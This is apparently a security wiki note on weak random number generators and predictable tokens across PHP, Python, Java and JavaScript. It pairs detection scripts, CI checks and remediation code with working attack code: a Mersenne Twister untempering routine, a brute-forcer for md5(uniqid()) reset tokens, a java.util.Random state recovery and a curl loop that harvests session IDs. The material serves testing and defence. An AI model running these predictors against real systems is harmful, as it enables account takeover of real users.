# Weak-Randomness-and-Token-Prediction

Session identifiers, password-reset links, CSRF tokens, API keys and "unguessable" filenames are only as strong as the generator behind them, and every mainstream language ships a fast non-cryptographic PRNG whose entire future output can be reconstructed from a handful of observed values.

> [!warning] Authorised use only
> Predicting a token means minting a credential for somebody else's account. A recovered reset token gives you a real user's password, and a predicted session identifier gives you their live session — both attributed to them in the target's logs. Run these techniques only against systems you have written authorisation to test, use accounts you control as the victim wherever possible, and destroy any recovered PRNG state or token at engagement close.

---

## Overview

There are two families of random number generator, and applications confuse them constantly.

A **general-purpose PRNG** — Mersenne Twister in PHP and Python, a 48-bit linear congruential generator in `java.util.Random`, xorshift128+ in V8's `Math.random()` — is built for speed and statistical uniformity. It has a small internal state, a fully deterministic update rule, and **no** design goal of hiding that state from an observer of its output. Given enough outputs, the state is recoverable by construction, and every value it will ever produce becomes computable.

A **CSPRNG** — `random_bytes()`, `secrets`, `SecureRandom`, `crypto.randomBytes` — is seeded from the operating system's entropy pool and is designed so that observing output reveals nothing about the state. This is the only acceptable source for anything a security decision depends on.

The gap between them is not academic. The `java.util.Random` state can be recovered from **two** consecutive outputs. Python's Mersenne Twister needs 624. PHP's `uniqid()` is a hex-encoded microsecond timestamp with roughly 20 bits of entropy, so `md5(uniqid())` — still a common reset-token idiom — is brute-forceable in about three million hashes. And when the seed itself comes from the clock, no output samples are needed at all: the attacker simply tries every plausible seed value.

The canonical demonstration that this matters at scale is `CVE-2008-0166` — "OpenSSL 0.9.8c-1 up to versions before 0.9.8g-9 on Debian-based operating systems uses a random number generator that generates predictable numbers" (published 13 May 2008, CVSS v3.1 7.5 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`). A single patch that removed an entropy source reduced the SSH and TLS key space to 32,768 possibilities, and the affected keys remained in circulation for years.

---

## How It Works

### Entropy budget

Two independent quantities decide whether a token is guessable, and both must hold:

1. **Seed entropy** — how many distinct internal states the generator could have started from.
2. **State recoverability** — how many outputs an observer needs to reconstruct the state exactly.

A 32-character hex token *looks* like 128 bits. If it is `md5(mt_rand())`, its real entropy is at most 32 bits — the size of the `mt_rand()` output — and if the generator was seeded from `time()`, it is closer to 20 bits over a plausible window. Length is decoration; the source is what counts.

### The generators, and what they cost to break

| Source | Internal state | Outputs needed to predict | Practical cost |
| --- | --- | --- | --- |
| `time()` / `microtime()` / `System.currentTimeMillis()` as the token | 0 (it *is* the clock) | 0 | Seconds; try a window around the request timestamp. |
| PHP `uniqid()` | 32-bit seconds + 20-bit microseconds | 0 | ~10⁶ hashes per candidate second. |
| `java.util.Random` (48-bit LCG) | 48 bits | **2** consecutive `nextInt()` | 2¹⁶ = 65,536 candidates; milliseconds. |
| PHP `mt_rand()` / Python `random` (MT19937) | 19,937 bits (624 × 32-bit words) | **624** consecutive 32-bit outputs | Linear-time untempering; instant. |
| PHP `mt_rand()` seeded from `time()` | 32 bits, but effectively ~20 over a window | 1 (to confirm) | Seconds. |
| V8 `Math.random()` (xorshift128+) | 128 bits | ~4–5 consecutive doubles | Seconds with an SMT solver. |
| Sequential / incrementing IDs | — | 1 | Immediate. |
| A CSPRNG with ≥128 bits | ≥128 bits | Infeasible | Not attackable. |

### Mersenne Twister: untempering

MT19937 emits each word through an invertible "tempering" function of shifts and XORs. Because it is invertible, an attacker who sees 624 raw 32-bit outputs can run each backwards to recover the corresponding state word, load all 624 into a clone, and produce the exact same sequence from that point on.

```python
def untemper(y):
    y ^= y >> 18
    y ^= (y << 15) & 0xefc60000
    x = y                                   # invert y ^= (y << 7) & 0x9d2c5680
    for _ in range(5):
        x = y ^ ((x << 7) & 0x9d2c5680)
    y = x
    x = y                                   # invert y ^= y >> 11
    for _ in range(3):
        x = y ^ (x >> 11)
    return x & 0xffffffff
```

The caveat that matters in practice: this needs **raw, consecutive** 32-bit words. If the application takes `mt_rand(1, 100)` or hashes the output, you must first reverse that mapping — often impossible, which is why the time-seeding route is usually the better one against PHP.

### java.util.Random: a 48-bit LCG

The Javadoc specifies the algorithm exactly, which is all an attacker needs:

```text
state = (state * 0x5DEECE66D + 0xB) mod 2^48
nextInt() returns the top 32 bits of the NEXT state
new Random(seed) sets state = (seed ^ 0x5DEECE66D) mod 2^48
```

One `nextInt()` output reveals the top 32 bits of the state, leaving only 16 unknown. Iterate all 65,536, step the recurrence once, and keep the candidate whose next value matches the second observed output. The state is now exact.

### Time-seeded generators need no outputs at all

`mt_srand(time())`, `new Random(System.currentTimeMillis())`, `srand(getpid() ^ time(NULL))` — in each case the attacker knows the request timestamp to within a second or two and simply enumerates the window. This is the most common real-world instance and the easiest to exploit, because it does not require harvesting hundreds of samples.

---

## Finding It

**Collect a large sample.** Fifty tokens tell you nothing; five hundred to a few thousand start to show structure. Automate account creation, password-reset requests or logouts, and store the raw values.

```bash
# Harvest, then check the two cheapest signals: duplicates and a shared prefix
for i in $(seq 1 500); do
  curl -s -o /dev/null -D - http://target/login -d 'user=probe&pass=probe' \
    | grep -oP 'SESSIONID=\K[^;]+'
done > tokens.txt
sort tokens.txt | uniq -d | head                          # duplicates are an instant finding
cut -c1-8 tokens.txt | sort | uniq -c | sort -rn | head   # shared prefix -> structure
```

```python
# Structure triage: per-position entropy. A position under ~1 bit is fixed structure.
import collections, math

toks = [l.strip() for l in open('tokens.txt') if l.strip()]
print("count", len(toks), "| distinct", len(set(toks)), "| lengths", set(map(len, toks)))
for pos in range(len(toks[0])):
    c = collections.Counter(t[pos] for t in toks)
    H = -sum((n / len(toks)) * math.log2(n / len(toks)) for n in c.values())
    print(f"pos {pos:>2}: {H:5.2f} bits ({len(c)} distinct)" + ("  <-- LOW" if H < 1.0 else ""))
```

Signals worth chasing, in rough order of value:

| Observation | Implication |
| --- | --- |
| Token decodes to a readable timestamp or a small integer | No entropy at all. |
| Exactly 13 lowercase hex characters, first 8 tracking the clock | PHP `uniqid()`. |
| 32 hex chars (MD5) or 40 (SHA-1) of a *short* input | Hash of a weak value; the hash adds no entropy. |
| Any byte position with under ~1 bit of entropy across the sample | Fixed or near-fixed structure — a version tag, a checksum, a truncated counter. |
| Tokens issued close in time share a long prefix | Time or counter seeding. |
| Consecutive integer deltas are small and positive | Sequential allocation. |
| Base64 of exactly 16/32 raw bytes with full entropy everywhere | Probably a CSPRNG — move on. |

**Burp Sequencer** is the standard black-box entropy analyser for this and is worth running whenever Burp is in the toolchain; note that it is **not installed in this environment**, so the Python triage above is the working path here. The FIPS-style tests it reports are a screening tool, not proof — a generator can pass every statistical test and still be trivially predictable, because statistical uniformity and unpredictability are different properties. MT19937 passes almost everything.

**Source review is decisive and much faster.** One grep usually settles it:

```bash
# The dangerous set, per language
grep -rniE '\b(rand|mt_rand|srand|mt_srand|uniqid|lcg_value|str_shuffle|array_rand)\s*\(' --include='*.php' .
grep -rniE '\brandom\.(random|randint|randrange|choice|choices|sample|shuffle|getrandbits)\s*\(|uuid1\(' --include='*.py' .
grep -rniE 'new\s+Random\s*\(|Math\.random\s*\(' --include='*.java' --include='*.js' --include='*.ts' --include='*.cs' .

# The safe set — its ABSENCE from the files above is what makes the hit a finding
grep -rniE 'random_bytes|random_int|secrets\.|os\.urandom|uuid4|SecureRandom|crypto\.(randomBytes|randomUUID|getRandomValues)|RandomNumberGenerator' .
```

Any hit from a "dangerous set" grep on a line that also produces a token, key, password, nonce, salt, filename or identifier is the finding. See [[Source-to-Sink-Taint-Tracing]] for tracing the value from generator to response, and [[PHP-Sink-Taxonomy]] / [[Python-Sink-Taxonomy]] / [[Java-Sink-Taxonomy]] / [[Node-JS-Sink-Taxonomy]] / [[DotNet-Sink-Taxonomy]] for the per-language catalogues.

---

## Exploitation

All output below was produced on this machine: PHP 8.4.22, Python 3.13.14, Node v24.18.0 (V8 13.6.233.17), OpenJDK 25.

### 1. PHP `uniqid()` and `md5(uniqid())`

`uniqid()` returns 13 lowercase hex characters: 8 for the Unix timestamp in seconds, 5 for the microsecond component. That is roughly 20 bits of variable entropy per second — and consecutive calls are adjacent, not random:

```text
uniqid()  : 6a86d0c8057ec
uniqid()  : 6a86d0c8057ef          <-- three microseconds later
uniqid('', true) : 6a86d0c8057f20.97291765
```

Decomposing one:

```text
uniqid()            : 6a86d0d3e70a7
  sec  part 0x6a86d0d3 = 1787220179 -> 2026-08-20 10:02:59
  usec part 0xe70a7    = 946343
time()              : 1787220179          <-- matches exactly
```

A reset token of `md5(uniqid())` therefore has one unknown: the microsecond count, bounded by `0x00000`–`0xFFFFF`. Brute-forcing it over a three-second window is three million MD5 operations — under a second of CPU:

```php
<?php
// attack.php — recover the preimage of md5(uniqid()) around a known request time
$tok   = 'fd885553d10e937aa6b60ca64b80cca7';   // captured from the reset email/link
$now   = 1787220179;                            // Date: header of the response, or your own clock
$found = null;
for ($s = $now - 1; $s <= $now + 1 && !$found; $s++) {
    for ($u = 0; $u < 0x100000; $u++) {
        $cand = sprintf('%08x%05x', $s, $u);
        if (md5($cand) === $tok) { $found = $cand; break; }
    }
}
echo $found ?: "not found", "\n";
```

Verified run:

```text
victim reset token   : fd885553d10e937aa6b60ca64b80cca7
brute-forced preimage: 6a86d0d3e8a62
```

Knowing the preimage is often unnecessary — the point is that you can *generate* the victim's token from their request time. Issue a reset for the target account, note the second, and enumerate. `uniqid('', true)` appends `lcg_value()` output, which is itself a non-cryptographic combined LCG and adds no meaningful resistance.

### 2. PHP `mt_rand()` seeded from the clock

`mt_rand()` is Mersenne Twister; `rand()` has been an alias for it since PHP 7.1. Seeding is fully reproducible:

```php
<?php
mt_srand(1755680000);
for ($i = 0; $i < 5; $i++) echo mt_rand(), " ";     // 933506452 336336280 1298921268 622639068 1535004628
echo "\n";
mt_srand(1755680000);
for ($i = 0; $i < 5; $i++) echo mt_rand(), " ";     // identical sequence, every time
```

If the application calls `mt_srand(time())` — or omits the seed on a build where it is derived from the clock — enumerating a ±300-second window is 601 candidate seeds:

Recovering it is a 601-iteration loop: `mt_srand($t)` then `md5(mt_rand())` for each candidate
`$t` in `time()-300 … time()+300`, compared against the observed token.

Two PHP-specific traps worth knowing:

- `mt_srand($seed, MT_RAND_PHP)` selects the **legacy, incorrect** MT variant PHP shipped before 7.1 (`MT_RAND_PHP` is `1`, `MT_RAND_MT19937` is `0`). The two produce completely different sequences from the same seed — `mt_srand(12345, MT_RAND_PHP)` gives `162946439 247161732 1463094264`, while `MT_RAND_MT19937` gives `1996335345 1911592690 679411342`. If your predictions are wrong, try the other mode.
- `mt_getrandmax()` is `2147483647`, so `mt_rand()` yields 31 bits, not 32 — an off-by-one that breaks naive untempering.

`php_mt_seed` is the standard seed-recovery tool for the case where you have outputs but no timestamp. It is **not installed in this environment**; see [its project page](https://www.openwall.com/php_mt_seed/) for the documented usage.

### 3. Python `random`: full state recovery from 624 outputs

```python
# mt.py — recover MT19937 state from 624 raw 32-bit outputs and predict the next values
import random

observed = [random.getrandbits(32) for _ in range(624)]   # harvested from the target
future   = [random.getrandbits(32) for _ in range(3)]     # what we want to predict

state = tuple(untemper(v) for v in observed)              # untemper() defined above
clone = random.Random()
clone.setstate((3, state + (624,), None))                 # version 3, 624 words, index 624
predicted = [clone.getrandbits(32) for _ in range(3)]
print("actual   :", future)
print("predicted:", predicted)
print("MATCH    :", predicted == future)
```

Verified run against an OS-seeded generator — the attacker knows nothing about the seed and still predicts exactly:

```text
observed[0:3] : [3098348074, 156811863, 3433857559]
next 3 actual : [2237065534, 294059032, 1794947720]
next 3 predict: [2237065534, 294059032, 1794947720]
MATCH         : True
```

`randcrack` automates this and is **not installed here**; the twenty lines above are the whole algorithm.

### 4. `java.util.Random`: two outputs are enough

The Javadoc states plainly that `java.util.Random` instances are "not cryptographically secure". Its 48-bit LCG falls to a 2¹⁶ search:

```java
// Attacker: given two consecutive nextInt() values, recover the state and predict the third.
long high = (((long) t1) << 16) & 0xFFFFFFFFFFFFL;      // t1 reveals the top 32 state bits
for (long low = 0; low < (1 << 16); low++) {
    long cand = high | low;
    long next = (cand * 0x5DEECE66DL + 0xBL) & ((1L << 48) - 1);
    if ((int) (next >>> 16) == t2) {                     // confirmed by the second output
        long after = (next * 0x5DEECE66DL + 0xBL) & ((1L << 48) - 1);
        System.out.println("predicted t3 = " + (int) (after >>> 16));
        break;
    }
}
```

Verified run on OpenJDK 25:

```text
seed (currentTimeMillis) = 1787220191836
observed tokens: 168888604 -2020079561 1640505829
recovered state after t1 = 11068283565800
predicted t3 = 1640505829   actual t3 = 1640505829
```

If the seed came from `System.currentTimeMillis()`, an even cheaper route exists: enumerate milliseconds around the request time and check `(seed ^ 0x5DEECE66D)` directly. Note also that `UUID.randomUUID()` is **safe** — it uses `SecureRandom` internally — while `new Random().nextLong()` formatted as a UUID is not.

### 5. V8 `Math.random()`

MDN states that `Math.random()` "does not provide cryptographically secure random numbers", and V8 has implemented it with **xorshift128+** since V8 4.9 (2015). The 128-bit state is recoverable from roughly four or five consecutive raw doubles by expressing the recurrence as constraints and solving with an SMT solver such as Z3.

Two caveats, both version-dependent. V8 generates `Math.random()` values in a **cache** and returns
them in an implementation-defined order, so "consecutive" outputs as your JavaScript sees them are
not necessarily consecutive generator outputs — any predictor must target the specific V8 build
(here, Node v24.18.0 ships V8 13.6.233.17). And the state is per-context: a reload, a new worker or a
new isolate reseeds it. In practice the full predictor is rarely needed — `Math.random()` producing a
security token is a high-severity finding on its own.

### 6. Sequential and structured identifiers

The cheapest attack of all. Decode a Base64 token and check whether it contains an incrementing integer, a database primary key, or a timestamp:

```bash
echo 'MTAwMToxNzg3MjIwMTc5' | base64 -d      # 1001:1787220179  -> userId:issuedAt
```

At that point token prediction is arithmetic, and the finding usually escalates into [[Insecure-Direct-Object-References(IDOR)]] territory as well.

---

## Impact

| Aspect | Consequence |
| --- | --- |
| Authentication | Predicted session identifiers give direct account takeover with no credentials and no user interaction. |
| Account recovery | Predicted reset tokens give permanent takeover — the attacker sets the password. This is the single most damaging instance of the class. |
| Authorisation | Predictable "unguessable URL" tokens (invite links, shared documents, signed download URLs) expose data whose only protection was the identifier. |
| Confidentiality | Predictable filenames for uploads, exports and backups expose data by direct request. |
| Cryptography | A weak nonce or IV undermines otherwise-correct AEAD; a weak key is `CVE-2008-0166` all over again. See [[Crypto-and-Configuration/Cryptographic-Flaws/ECB-and-CBC-Mode-Attacks|ECB and CBC Mode Attacks]]. |
| CSRF | A predictable CSRF token nullifies the control entirely. |
| Scope | Systemic, not per-user: one recovered generator state predicts every token issued afterwards, for every user, until the process restarts. |
| Detectability | Low. Exploitation is a handful of well-formed requests, and a successfully predicted token produces a *valid* session with no failed attempts to alert on. |

---

## Detection

The offensive side is quiet, so detection must lean on generation-time controls and on impossible-state alerting.

**Detect it in your own code, in CI.** This is the highest-value control by a wide margin, because the flaw is a static property of the source.

```bash
#!/usr/bin/env bash
# ci/no-weak-random.sh — fail the build on non-CSPRNG use outside tests
set -euo pipefail
if grep -rniE '\b(mt_rand|rand|srand|mt_srand|uniqid|lcg_value|str_shuffle)\s*\(' \
     --include='*.php' src/ | grep -viE '(test|fixture|seed|benchmark)'; then
  echo "ERROR: non-cryptographic RNG in application code" >&2; exit 1
fi
```

Equivalent enforced rules exist in most linters — `random_seed` / `insecure_random` families in Semgrep rulesets, PHPCS sniffs, `gosec` G404, Bandit `B311`, SpotBugs `PREDICTABLE_RANDOM`, and Roslyn analyser `CA5394`. See [[Static-Analysis-Rule-Authoring]] for writing them yourself; note that Semgrep and CodeQL are **not installed in this environment**, so the shell check above is the runnable path here.

**Measure entropy of issued tokens as a monitored property.** Sample the tokens your own application issues and assert the per-position entropy is near maximal, using the triage script from *Finding It* as a scheduled job. A regression — a new code path that generates identifiers differently — shows up immediately as a low-entropy byte position.

**Runtime signals for exploitation.**

- **Duplicate token issuance.** Two users receiving the same session ID or reset token means the generator's state collided. Alert at severity one; there is no benign explanation.
- **Reset tokens redeemed from a different IP, ASN or user agent than the one that requested them** — the strongest single indicator of a predicted reset token.
- **Reset tokens redeemed with no preceding request for that account**, or redeemed before the email could plausibly have been read.
- **Bursts of reset requests for one account**, or reset requests for many accounts from one source — the harvesting phase that a time-window brute force needs.
- **Session identifiers presented that the server never issued.** Log every unrecognised token; a client guessing has to miss many times before hitting, and those misses are the alert.
- **Sequential probing of "unguessable" URLs** — requests to invite, export or download tokens that do not exist, clustered by source.

**Verifying a fix.** Re-harvest 1,000 tokens after the change and re-run the entropy triage: every byte position should sit at or near the maximum for its charset (about 4 bits for hex, 6 for Base64url), no duplicates, no shared prefixes, and no correlation with issue time. Confirm in code that the generator is the platform CSPRNG — that the token is now at least 128 bits *before* any encoding, and that reset tokens are additionally single-use and time-bounded.

---

## Remediation

**Primary fix — use the platform CSPRNG, with at least 128 bits.**

```php
<?php
// VULNERABLE: ~20 bits of real entropy, derived entirely from the clock
$token = md5(uniqid());                                   // VULNERABLE
$token = sha1(mt_rand());                                 // VULNERABLE: 31 bits, MT state
$token = substr(str_shuffle('0123456789abcdef'), 0, 16);  // VULNERABLE: str_shuffle uses mt_rand
```

```php
<?php
// SECURE: 256 bits from the OS CSPRNG. random_bytes() throws on entropy failure
// rather than silently degrading — do not catch and fall back to mt_rand().
$token = bin2hex(random_bytes(32));
$pin   = random_int(100000, 999999);   // uniform, CSPRNG-backed, no modulo bias
```

```python
# VULNERABLE
import random
token = '%032x' % random.getrandbits(128)          # VULNERABLE: MT19937, recoverable
token = str(uuid.uuid1())                          # VULNERABLE: MAC address + timestamp

# SECURE
import secrets, uuid
token = secrets.token_urlsafe(32)                  # 256 bits, URL-safe Base64
token = secrets.token_hex(32)
token = str(uuid.uuid4())                          # 122 random bits from os.urandom
if not secrets.compare_digest(supplied, expected): # constant-time comparison
    raise Unauthorized()
```

```java
// VULNERABLE
String token = Long.toHexString(new Random().nextLong());     // VULNERABLE: 48-bit LCG

// SECURE: SecureRandom, 256 bits, URL-safe
SecureRandom rng = new SecureRandom();              // seeds from the OS; do NOT call setSeed()
byte[] raw = new byte[32];
rng.nextBytes(raw);
String token = Base64.getUrlEncoder().withoutPadding().encodeToString(raw);
// UUID.randomUUID() is also safe — it is backed by SecureRandom.
```

```javascript
// VULNERABLE
const token = Math.random().toString(36).slice(2);            // VULNERABLE: xorshift128+

// SECURE — Node.js
const crypto = require('crypto');
const token  = crypto.randomBytes(32).toString('base64url');  // 256 bits
const id     = crypto.randomUUID();                           // 122 random bits

// SECURE — browser
const raw = new Uint8Array(32);
crypto.getRandomValues(raw);                                  // Web Crypto API (W3C)
```

In .NET, `new Random()` and `Guid.NewGuid()` are both unsuitable — `Guid.NewGuid()` is nowhere
documented as cryptographically random. On .NET 6 or later use
`RandomNumberGenerator.GetBytes(32)` and `RandomNumberGenerator.GetInt32(lo, hi)` instead.

**Rules that hold regardless of language.**

| Rule | Why |
| --- | --- |
| ≥128 bits of entropy *before* encoding | 32 hex characters of a 32-bit value is still 32 bits. Generate 16–32 raw bytes, then encode. |
| Never seed a CSPRNG yourself | `SecureRandom.setSeed()` on some providers *supplements* rather than replaces, but seeding from a timestamp is always wrong. Let the OS do it. |
| Fail closed on entropy failure | `random_bytes()` throwing is correct behaviour. A `catch` that falls back to `mt_rand()` reintroduces the whole bug. |
| Never derive a token from user data | `md5($email . time())` has the entropy of `time()` and nothing more. |
| Hashing adds no entropy | `sha256(weak)` is exactly as guessable as `weak`. |
| Constant-time comparison | `hash_equals`, `secrets.compare_digest`, `MessageDigest.isEqual`, `crypto.timingSafeEqual`, `CryptographicOperations.FixedTimeEquals`. |
| Do not reuse the token generator for IVs and nonces | Same requirement, different failure mode — see [[Crypto-and-Configuration/Cryptographic-Flaws/ECB-and-CBC-Mode-Attacks|ECB and CBC Mode Attacks]]. |

**Reset tokens specifically** need more than entropy. Bind, expire, and burn:

```python
# SECURE: unguessable AND single-use AND bound AND short-lived
import secrets, hashlib, datetime

def issue_reset(user_id: int) -> str:
    token = secrets.token_urlsafe(32)                      # 256 bits
    db.execute("INSERT INTO password_resets (user_id, token_hash, expires_at, used) "
               "VALUES (?, ?, ?, 0)",
               (user_id,
                hashlib.sha256(token.encode()).hexdigest(),   # store the HASH, not the token
                datetime.datetime.now(datetime.UTC) + datetime.timedelta(minutes=15)))
    return token                                           # emailed once, never logged
```

- **Single use** — mark redeemed atomically, in the same transaction as the password change.
- **Short expiry** — 15 to 60 minutes; a 24-hour window is 24 hours of brute-force budget.
- **Bound to the user**, and invalidate every other outstanding token for that account on issue.
- **Stored hashed**, so a database read does not hand over live reset capability.
- **Invalidate all sessions** on successful reset.
- **Rate-limit issuance and redemption** per account and per source — see [[Rate-limiting]].

**Sessions specifically**: prefer the framework's session manager over a hand-rolled identifier. `session.use_strict_mode=1` in PHP, `SESSION_COOKIE_SECURE`/`HttpOnly` in Django, `secure`/`httpOnly`/`sameSite` in Express — and regenerate the identifier on every privilege change. See [[Session-Management-Vulnerabilities]] and [[Cookie-Attributes]].

**Non-fixes.** Making the token longer without changing its source. Hashing a weak value. Adding a static "pepper" (constant, therefore no entropy). Base64-wrapping. Adding the username, the user agent or the IP address — all attacker-known. Mixing several weak sources: the total is bounded by their combined entropy, not the sum of their lengths.

---

## References

- [NIST SP 800-90A Rev. 1 — Recommendation for Random Number Generation Using Deterministic Random Bit Generators](https://csrc.nist.gov/pubs/sp/800/90/a/r1/final) (NIST).
- [RFC 4086 — Randomness Requirements for Security](https://datatracker.ietf.org/doc/html/rfc4086) (IETF) — BCP 106; still the clearest statement of the problem.
- [NVD — CVE-2008-0166](https://nvd.nist.gov/vuln/detail/CVE-2008-0166) — the Debian OpenSSL predictable-PRNG incident.
- [Java SE API — `java.util.Random`](https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/util/Random.html) — documents the 48-bit LCG, its exact constants, and that instances are not cryptographically secure.
- [MDN — `Math.random()`](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Math/random) — "does not provide cryptographically secure random numbers".
- [V8 blog — "There's Math.random(), and then there's Math.random()"](https://v8.dev/blog/math-random) — the move to xorshift128+ in V8 4.9.
- [PHP Manual — `random_bytes`](https://www.php.net/manual/en/function.random-bytes.php) and [`mt_rand`](https://www.php.net/manual/en/function.mt-rand.php) — including the `MT_RAND_PHP` legacy-mode caveat.
- [Python documentation — `secrets`](https://docs.python.org/3/library/secrets.html); the `random` module is documented as "not suitable for security purposes".
- [php_mt_seed — Openwall](https://www.openwall.com/php_mt_seed/) — seed recovery for PHP's `mt_rand`; not installed in this environment.
- [OWASP Cheat Sheet Series — Secrets Management](https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html)

---

## Related

- [[Crypto-and-Configuration/Cryptographic-Flaws/Padding-Oracle-Attacks|Padding Oracle Attacks]] — forging a token by breaking its encryption rather than predicting its contents.
- [[Crypto-and-Configuration/Cryptographic-Flaws/Hash-Length-Extension-Attacks|Hash Length Extension Attacks]] — forging a token's signature when the construction, rather than the entropy, is the flaw.
- [[Crypto-and-Configuration/Cryptographic-Flaws/ECB-and-CBC-Mode-Attacks|ECB and CBC Mode Attacks]] — where a weak IV or nonce from the same generator undermines otherwise-correct encryption.
- [[Cryptographic-Vulnerabilities]] — the application-layer crypto catalogue this note expands on.
- [[Session-Management-Vulnerabilities]] — what a predicted session identifier is actually worth.
- [[Authentication-Testing/Password-Reset|Password Reset]] — the reset flow whose token this attack targets, and the logic flaws that sit alongside it.
- [[Password-Reset-Broken-Logic]] — the non-cryptographic route to the same outcome.
- [[Insecure-Direct-Object-References(IDOR)]] — where sequential identifiers escalate once prediction is established.
- [[Rate-limiting]] — the control that makes a time-window brute force impractical.
- [[Static-Analysis-Rule-Authoring]] — encoding the "non-CSPRNG in a security path" rule so it fails the build.
